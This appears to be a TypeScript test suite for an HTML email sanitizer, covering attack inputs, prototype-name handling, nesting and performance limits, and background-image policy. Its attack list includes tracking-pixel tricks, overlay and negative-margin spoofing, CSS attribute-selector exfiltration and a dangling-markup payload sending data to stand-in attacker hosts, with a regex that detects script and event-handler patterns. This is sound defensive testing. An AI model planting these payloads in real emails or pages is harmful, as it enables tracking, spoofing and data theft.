  '<p style="background: \\75 rl(https://tracker.example/r)">x</p>',
  '<div style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999">overlay</div>',
  '<div style="margin-top:-1000px">over the app</div>',
  // small negative margins that reach out where vertical-align would not: em of a large font, nesting, blocks
  '<p style="font-size:500px;line-height:0"><img style="display:inline-block;height:400px;margin-bottom:-1em"></p>',
  '<span style="display:inline-block;margin-top:-16px">'.repeat(30) + 'x',
  '<div style="display:flex">' + '<span style="display:inline-block;float:left;margin-top:-16px;margin-bottom:-16px">'.repeat(30) + 'x</div>',
  '<p>x<br><img style="margin-bottom:-16px;margin-left:-16px;margin-right:-16px"></p>',
  '<p style="margin:-16px -1em -16px">x</p>',
  '<style>p::before { content: "fake" } a:visited { color: red } input[value^="a"] { background: url(https://k.example/a) }</style><p>x</p>',
  '<style>@font-face { font-family: X; src: url(https://evil.example/f.woff) } p { font-family: X }</style><p>x</p>',
  '<video poster="https://tracker.example/v.jpg"></video><input type=image src="https://tracker.example/i">',
  '<img srcset="https://tracker.example/s.jpg 2x" lowsrc="https://tracker.example/l.jpg">',
  '<table background="https://tracker.example/t.jpg"><tr><td>x</table>',
  '<img src="https://attacker.example/?secret=<p>plaintext follows</p>',
  '<a href="https://ok.example" style="display:block;width:10000px;height:10000px">x</a>',
];

describe('attacks', () => {
  for (const html of ATTACKS) {
    test(html.slice(0, 70), () => {
      const b = parse(html);
      invariants(b);
      // the tree, without the origins of the remote images it blocked (reported, so that an app can offer to load them)
      const json = JSON.stringify({ ...b, images: undefined });
      expect(json).not.toMatch(/javascript:|vbscript:|data:text|onerror|onload|evil\.example|tracker\.example|\bk\.example|attacker\.example\/\?/i);
      for (const e of els(b)) {
        for (const side of ['top', 'right', 'bottom', 'left'] as const) expect(e.style[`margin-${side}`] ?? '', 'negative margin').not.toMatch(/^-/);
        // a lowered image's vertical-align is within vertical-align's own bound (about one em)
        const va = /^-(\d+(?:\.\d+)?)(px|em)$/.exec(e.style['vertical-align'] ?? '');
        if (va) expect(Number(va[1]) * (va[2] === 'em' ? 16 : 1), 'vertical-align bound').toBeLessThanOrEqual(16);
        expect(DROP.has(e.tag)).toBe(false);
      }
    });
  }
  // an email may name what every object has (`constructor`, `__proto__`): as a tag, an attribute's value, a
  // property, a unit, a class. None is in a table of the library's, and each parsed as any unknown name does
  const NAMES = [
    '<constructor>x</constructor>', '<__proto__>x</__proto__>', '<valueof>x', '<img align=constructor>', '<img align=__proto__>',
    '<p style="constructor: inherit">x', '<p style="constructor: red">x', '<p style="__proto__: 1px">x', '<p style="width: 5constructor; height: 5__proto__">x',
    '<p style="color: hsl(120constructor 50% 50%)">x', '<style>@media (min-width: 5constructor) { p { color: red } } @media (min-resolution: 2constructor) { p { color: blue } }</style><p>x',
    '<style>constructor { color: red } .constructor, #constructor, __proto__ { color: blue } p { constructor: inherit; __proto__: inherit }</style><p class="constructor __proto__" id="constructor">x</p><constructor class=constructor>y',
    '<ol type=constructor><li value=constructor dir=constructor lang=constructor>x</ol>', '<font size=constructor color=constructor face=constructor>x',
    '<table border=constructor cellpadding=__proto__ align=constructor valign=constructor><tr><td align=constructor valign=__proto__ scope=constructor>x',
    '<div id=constructor><a href="#constructor">x</a><a href="#__proto__">y</a><a name=__proto__>z</a><img src="cid:constructor"><img src="cid:__proto__"></div>',
    '<meta name="color-scheme" content="constructor"><div class="constructor gmail_quote">q</div><blockquote type=constructor>x</blockquote>',
  ];
  for (const html of NAMES) {
    test(html.slice(0, 70), () => {
      for (const o of [undefined, { images: 'allow', cid: '/c?id={cid}', media: 'narrow' }] as const) {
        const b = parse(html, o);
        invariants(b, o ?? {});
        for (const e of els(b)) for (const v of [...Object.values(e.style), ...Object.values(e.attrs)]) expect(typeof v).toBe('string');
      }
    });
  }
  test('an unknown tag is a span, whatever its name', () => {
    expect(els(parse('<constructor>a</constructor><hasownproperty>b</hasownproperty><tostring>c</tostring>')).map((e) => e.tag)).toEqual(['span', 'span', 'span']);
    expect(els(parse('<img align=constructor width=5 height=5>'))[0]!.style['vertical-align']).toBeUndefined();
    expect(els(parse('<p style="constructor: inherit; color: red">x'))[0]!.style).toEqual({ color: 'red' });
  });
  test('nesting is bounded', () => {
    const b = parse('<div>'.repeat(5000) + 'x');
    let depth = 0;
    let n: Node | Body = b;
    while (n.type !== 'text' && n.children.length) {
      n = n.children[0];
      depth++;
    }
    expect(depth).toBeLessThanOrEqual(260);
  });
  test('a megabyte of email parses within a second', () => {
    const one = readFileSync(join(CORPUS, 'newsletter.html'), 'utf8');
    const body = one.slice(one.indexOf('<body'), one.indexOf('</body>'));
    const big = one.replace(body, body.repeat(Math.ceil(1_000_000 / body.length)));
    const t = performance.now();
    parse(big);
    expect(performance.now() - t).toBeLessThan(1000);
  });
});

describe('background images', () => {
  const bgs = (b: Body) => els(b).filter((e) => e.background || e.darkBackground !== undefined).map((e) => ({ tag: e.tag, src: e.background?.src, ...(e.darkBackground !== undefined ? { dark: e.darkBackground?.src ?? null } : {}) }));
  const allow = { images: 'allow' } as const;
  test('the case that started this: an animation in an empty box, a poster under it', () => {
    const b = parse('<div style="width:146px;height:146px;margin:0 auto;background:url(https://i.example/a.gif) center / contain no-repeat, url(https://i.example/a.png) center / contain no-repeat;border-radius:20px;overflow:hidden"></div>', allow);
    invariants(b, allow);
    expect(first(b, 'div').background).toEqual({
      src: 'https://i.example/a.gif', size: 'contain', position: 'left 50% top 50%', repeat: 'no-repeat no-repeat',
      layer: { left: '0', top: '0', width: '100%', height: '100%', 'object-fit': 'contain', 'object-position': 'left 50% top 50%' },
    });
    expect(b.images.origins).toEqual(['https://i.example']);
  });
  test('the layer: the image\'s geometry for each size and position', () => {
    const layer = (css: string) => first(parse(`<div style="${css}">x</div>`, allow), 'div').background!.layer;
    expect(layer('background:url(https://i.example/x) right 10px bottom 20% / 60px auto no-repeat')).toEqual({ width: '60px', height: 'auto', 'object-fit': 'fill', right: '10px', top: '80%', translate: '0 -80%' });
    expect(layer('background:url(https://i.example/x) 30% 70% no-repeat')).toEqual({ width: 'auto', height: 'auto', 'object-fit': 'fill', left: '30%', top: '70%', translate: '-30% -70%' });
    expect(layer('background:url(https://i.example/x) -10px -5px no-repeat')).toEqual({ width: 'auto', height: 'auto', 'object-fit': 'fill', left: '-10px', top: '-5px' });
    expect(layer('background:url(https://i.example/x) 0 0 / 100% 100% no-repeat')).toEqual({ left: '0', top: '0', width: '100%', height: '100%', 'object-fit': 'fill', 'object-position': 'left 0% top 0%' });
    expect(layer('background:url(https://i.example/x) right 5% bottom 5px no-repeat')).toEqual({ width: 'auto', height: 'auto', 'object-fit': 'fill', left: '95%', bottom: '5px', translate: '-95% 0' });
  });
  test('under the same policy as an image: blocked, allowed, proxied, cid:, data:, a decrypted body', () => {
    const html = '<div style="background:url(https://i.example/x.png)">x</div><td background="cid:hero@x">y</td><p style="background-image:url(data:image/png;base64,AAAA)">z</p><div style="background:url(/relative.png)">r</div><div style="background:url(data:image/svg+xml;base64,AAAA)">s</div>';
    expect(bgs(parse(html))).toEqual([{ tag: 'p', src: 'data:image/png;base64,AAAA' }]);
    expect(parse(html).images.origins).toEqual(['https://i.example']);
    expect(bgs(parse(html, allow))).toEqual([{ tag: 'div', src: 'https://i.example/x.png' }, { tag: 'p', src: 'data:image/png;base64,AAAA' }]);
    expect(bgs(parse(html, { images: 'proxy', proxy: '/img?u={url}' }))[0]).toEqual({ tag: 'div', src: '/img?u=https%3A%2F%2Fi.example%2Fx.png' });
    expect(bgs(parse(html, { cid: { 'hero@x': '/att/1' } })).map((x) => x.src)).toEqual(['data:image/png;base64,AAAA']);
    expect(bgs(parse(`<table><tr>${html.replace('<td', '<td').replace('</td>', '</td>')}</tr></table>`, { cid: { 'hero@x': '/att/1' } })).map((x) => x.src)).toContain('/att/1');
    expect(bgs(parse(html, { images: 'allow', dataImages: 10 })).map((x) => x.src)).toEqual(['https://i.example/x.png']);
    expect(bgs(parse(html, { images: 'allow', encrypted: true })).map((x) => x.src)).toEqual(['data:image/png;base64,AAAA']);
    expect(bgs(parse(html, { images: 'allow', encrypted: true, consent: true })).map((x) => x.src)).toContain('https://i.example/x.png');
  });
  test('only where it can be drawn: a host with a box, not a pixel; else nothing loads and no origin is listed', () => {
    const html = (s: string) => parse(s, allow);
    const none = (s: string) => { const b = html(s); expect(bgs(b), s).toEqual([]); expect(b.images.origins, s).toEqual([]); };
    none('<span style="background:url(https://i.example/x)">inline tag</span>');
    none('<table background="https://i.example/x"><tr><td>a table</td></tr></table>');
    none('<table><tr background="https://i.example/x"><td>a row</td></tr></table>');
    none('<div style="display:inline;background:url(https://i.example/x)">inline</div>');
    none('<div style="width:1px;height:1px;background:url(https://i.example/x)"></div>');
    // a pixel's size on a box of any size: a beacon as well
    none('<div style="height:20px;background:url(https://i.example/x) 0 0 / 0 0 no-repeat">x</div>');
    none('<div style="height:20px;background:url(https://i.example/x) 0 0 / 1px 1px no-repeat">x</div>');
    expect(bgs(html('<div style="display:inline-block;background:url(https://i.example/x)">ib</div>'))).toHaveLength(1);
    // hidden by the email: kept, and counted, as an <img> there; the renderers never build it
    const hidden = html('<div style="display:none;background:url(https://i.example/x)">h</div>');
    expect(hidden.images.origins).toEqual(['https://i.example']);
    // the option off: none, nothing counted
    const off = parse('<div style="background:url(https://i.example/x)">x</div>', { images: 'allow', backgrounds: false });
    expect(bgs(off)).toEqual([]);
    expect(off.images.origins).toEqual([]);
    expect(() => parse('x', { backgrounds: 'yes' as never })).toThrow(/backgrounds/);
  });
  test('a budget per body: one rule cannot give ten thousand cells a large image', () => {
    const data = 'data:image/png;base64,' + 'A'.repeat(60_000);
    const cells = '<td>c</td>'.repeat(600);
    const b = parse(`<style>td { background-image: url(${data}) }</style><table><tr>${cells}</tr></table>`);
    // 1 MiB of src: 17 of them
    expect(bgs(b).length).toBe(Math.floor((1024 * 1024) / data.length));
    const small = parse(`<style>td { background-image: url(https://i.example/x) }</style><table><tr>${cells}</tr></table>`, allow);
    expect(bgs(small).length).toBe(500);
    // spent in document order: the hero around the cells keeps its own
    const hero = parse(`<style>td { background-image: url(https://i.example/x) }</style><div style="background:url(https://h.example/hero)"><table><tr>${cells}</tr></table></div>`, allow);
    expect(bgs(hero)[0]).toEqual({ tag: 'div', src: 'https://h.example/hero' });
    // past it, nothing is kept and no origin listed
    const past = parse(`<style>td { background-image: url(https://i.example/x) }</style><table><tr>${cells}</tr></table><div style="background:url(https://late.example/y)">late</div>`, allow);
    expect(bgs(past).map((x) => x.src)).not.toContain('https://late.example/y');
    expect(past.images.origins).toEqual(['https://i.example']);
  });
  test('a long value given to many elements is read once, or not kept: the parse stays linear', () => {
    const data = 'data:image/png;base64,' + 'A'.repeat(900_000);
    // as long, and different only at its end: V8 hashes a long string by its length, so a Map or a comparison reads all of it
    const other = 'data:image/png;base64,' + 'A'.repeat(899_999) + 'B';
    // each its own style, so that no two share a resolved style (the cascade's cache)
    const divs = Array.from({ length: 5000 }, (_, i) => `<div class="${i % 2 ? 'a' : 'b'}" style="width:${i}px">x</div>`).join('');
    const layers = Array.from({ length: 20_000 }, (_, i) => `url(https://i.example/${i})`).join(',');
    const nones = `background-image:${'none,'.repeat(20_000)}none;background-position:${'1px 2px,'.repeat(20_000)}0 0`;
    const dark = (css: string) => `@media (prefers-color-scheme: dark) { ${css} }`;
    for (const rule of [
      `div{background-image:url(${data})}`, `div{background-image:${layers}}`, `div{${nones}}`,
      `div{background-image:url(${data})} ${dark(`div{background-image:url(${other})}`)}`,
      `div{background-image:url(${data})} ${dark('div{background-position:center}')}`,
      `.a{background-image:url(${data})} .b{background-image:url(${data})}`,
    ]) {
      const t = performance.now();
      parse(`<style>${rule}</style>${divs}`, allow);
      // quadratic, this was seconds
      expect(performance.now() - t, rule.slice(0, 40)).toBeLessThan(1500);
    }
    // a long font-family the same way: one rule, a light and a dark one, a family attribute on every cell
    const name = 'a'.repeat(900_000), other2 = 'a'.repeat(899_999) + 'b';
    for (const rule of [`div{font-family:${name}}`, `div{font-family:${name}} ${dark(`div{font-family:${other2}}`)}`]) {
      const t = performance.now();
      const b = parse(`<style>${rule}</style>${divs}`);
      expect(performance.now() - t, rule.slice(0, 40)).toBeLessThan(1500);
      // and not in the tree, once per element
      expect(JSON.stringify(b).length).toBeLessThan(2_000_000);
    }
    // more layers than are read draw nothing under them
    const deep = parse(`<div style="background-image:${'none,'.repeat(40)}url(https://i.example/deep)">x</div>`, allow);
    expect(bgs(deep)).toEqual([]);
    expect(bgs(parse(`<div style="background-image:${'none,'.repeat(20)}url(https://i.example/deep)">x</div>`, allow))).toHaveLength(1);
  });
  test('the dark scheme\'s: swapped, removed, added; unchanged is absent', () => {
    const b = parse(`<style>.h { background: url(https://i.example/l.png) no-repeat }
      @media (prefers-color-scheme: dark) { .s { background-image: url(https://i.example/d.png) } .r { background: none } .a { background: url(https://i.example/only-dark.png) no-repeat } .c { color: #fff } }</style>
      <div class="h s">s</div><div class="h r">r</div><div class="a">a</div><div class="h c">c</div>`, allow);
    invariants(b, allow);
    expect(bgs(b)).toEqual([
      { tag: 'div', src: 'https://i.example/l.png', dark: 'https://i.example/d.png' },
      { tag: 'div', src: 'https://i.example/l.png', dark: null },
      { tag: 'div', src: undefined, dark: 'https://i.example/only-dark.png' },
      { tag: 'div', src: 'https://i.example/l.png' },
    ]);
    // either may load: both counted
    expect(b.images.origins).toEqual(['https://i.example']);
    // a box in the dark scheme only: drawn there
    const boxed = parse('<style>.b { display: inline } @media (prefers-color-scheme: dark) { .b { display: block } }</style><div class="b" style="background:url(https://i.example/x)">b</div>', allow);
    expect(bgs(boxed)).toEqual([{ tag: 'div', src: undefined, dark: 'https://i.example/x' }]);
  });
  test('a darkened hero: a translucent gradient over the image, however its longhands place it', () => {
    const overlay = (css: string) => first(parse(`<div style="${css}">x</div>`, allow), 'div').background?.overlay;
    const g = 'linear-gradient(rgba(0,0,0,.5),rgba(0,0,0,.5))';
    expect(overlay(`background-image:${g},url(https://i.example/a.png);background-size:cover;background-repeat:no-repeat;background-position:center`)).toBeDefined();
    expect(overlay(`background:${g},url(https://i.example/a.png);background-size:cover;background-repeat:no-repeat;background-position:right 10% bottom 20%`)).toBeDefined();
    // a length moves the gradient off the box: what shows is not one colour over the image
    expect(overlay(`background-image:${g},url(https://i.example/a.png);background-repeat:no-repeat;background-position:10px 0`)).toBeUndefined();
  });
  test('a light image is a colour of its own: the email keeps a light canvas on a dark page', () => {
    expect(parse('<div style="background-image:url(https://i.example/x)">x</div>', allow).light).toBe(true);
    // blocked: no image, no colour
    expect(parse('<div style="background-image:url(https://i.example/x)">x</div>').light).toBeUndefined();
  });
  test('the parse is kept per option; the tree is frozen; mail.unquoted sees a background as an image', async () => {
    const html = '<div style="background:url(https://i.example/x)">x</div>';
    expect(parse(html, allow)).toBe(parse(html, allow));
    expect(parse(html, { ...allow, backgrounds: false })).not.toBe(parse(html, allow));
    expect(Object.isFrozen(first(parse(html, allow), 'div').background)).toBe(true);
    const { unquoted } = await import('../sinter/tree.js');
    const reply = parse('<div style="background:url(https://i.example/x);height:40px"></div><div class="gmail_quote">old</div>', allow);
    expect(unquoted(reply)).not.toBe(reply);
  });
});
